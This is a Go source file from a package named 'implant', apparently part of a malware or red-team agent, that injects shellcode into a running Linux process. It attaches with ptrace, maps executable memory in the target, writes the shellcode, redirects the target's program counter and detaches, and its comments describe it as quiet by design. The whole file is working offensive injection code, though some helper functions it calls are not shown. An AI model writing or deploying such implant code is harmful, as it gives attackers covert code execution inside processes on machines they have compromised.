//go:build linux
// +build linux

package implant

// rinject on Linux (pure Go, no cgo): PTRACE_ATTACH → remote mmap RWX
// (syscall hijack) → process_vm_writev → hijack PC, keep a continuation
// for returning shellcode → PTRACE_DETACH.
//
// The injected code runs on the hijacked thread's own stack, so shellcode
// may use the stack freely. If it returns, execution resumes at the
// interrupted PC (arm64: LR; amd64: return address pushed on the stack).
//
// Quiet by design: no report on success, errors only.

import (
	"fmt"
	"os"
	"runtime"
	"syscall"
)

func rinjectInject(pid int, sc []byte) (string, error) {
	// ---- 0. verify target architecture (before touching the target) ----
	if exe, err := os.Readlink(fmt.Sprintf("/proc/%d/exe", pid)); err == nil {
		if arch := targetArchOfPath(exe); arch != "" && arch != runtime.GOARCH {
			return "", fmt.Errorf(
				"rinject: target arch %q does not match agent arch %q; rebuild the shellcode for the target",
				arch, runtime.GOARCH)
		}
	}

	// ---- 1. attach and wait for the stop ----
	if err := syscall.PtraceAttach(pid); err != nil {
		return "", fmt.Errorf(
			"rinject: PTRACE_ATTACH: %w (same-uid target or root; check kernel.yama.ptrace_scope)", err)
	}
	defer syscall.PtraceDetach(pid)

	var ws syscall.WaitStatus
	if _, err := syscall.Wait4(pid, &ws, 0, nil); err != nil {
		return "", fmt.Errorf("rinject: wait for stop: %w", err)
	}

	// ---- 2. save registers ----
	var regs syscall.PtraceRegs
	if err := syscall.PtraceGetRegs(pid, &regs); err != nil {
		return "", fmt.Errorf("rinject: get regs: %w", err)
	}
	origPC := getPCRegArch(&regs)

	// ---- 3. remote mmap RWX and write the shellcode ----
	mapSize := (uintptr(len(sc)) + 0xFFF) &^ 0xFFF
	remoteAddr, err := remoteMmap(pid, mapSize)
	if err != nil {
		return "", fmt.Errorf("rinject: remote mmap: %w", err)
	}

	if n, werr := processVmWritev(pid, remoteAddr, sc); werr != nil || n != len(sc) {
		// fallback: word-by-word through ptrace
		word := make([]byte, 8)
		for off := 0; off < len(sc); off += 8 {
			for i := range word {
				word[i] = 0
			}
			end := off + 8
			if end > len(sc) {
				end = len(sc)
			}
			copy(word, sc[off:end])
			if _, perr := syscall.PtracePokeData(pid, remoteAddr+uintptr(off), word); perr != nil {
				return "", fmt.Errorf("rinject: write at +%d: %w", off, perr)
			}
		}
	}

	// ---- 4. arrange continuation, hijack the PC ----
	if err := prepareReturnArch(pid, &regs, origPC); err != nil {
		return "", fmt.Errorf("rinject: continuation: %w", err)
	}
	setPCRegArch(&regs, uint64(remoteAddr))
	if err := syscall.PtraceSetRegs(pid, &regs); err != nil {
		return "", fmt.Errorf("rinject: set regs: %w", err)
	}

	// ---- 5. detach and let it run ----
	if err := syscall.PtraceDetach(pid); err != nil {
		return "", fmt.Errorf("rinject: detach: %w", err)
	}
	return "", nil
}
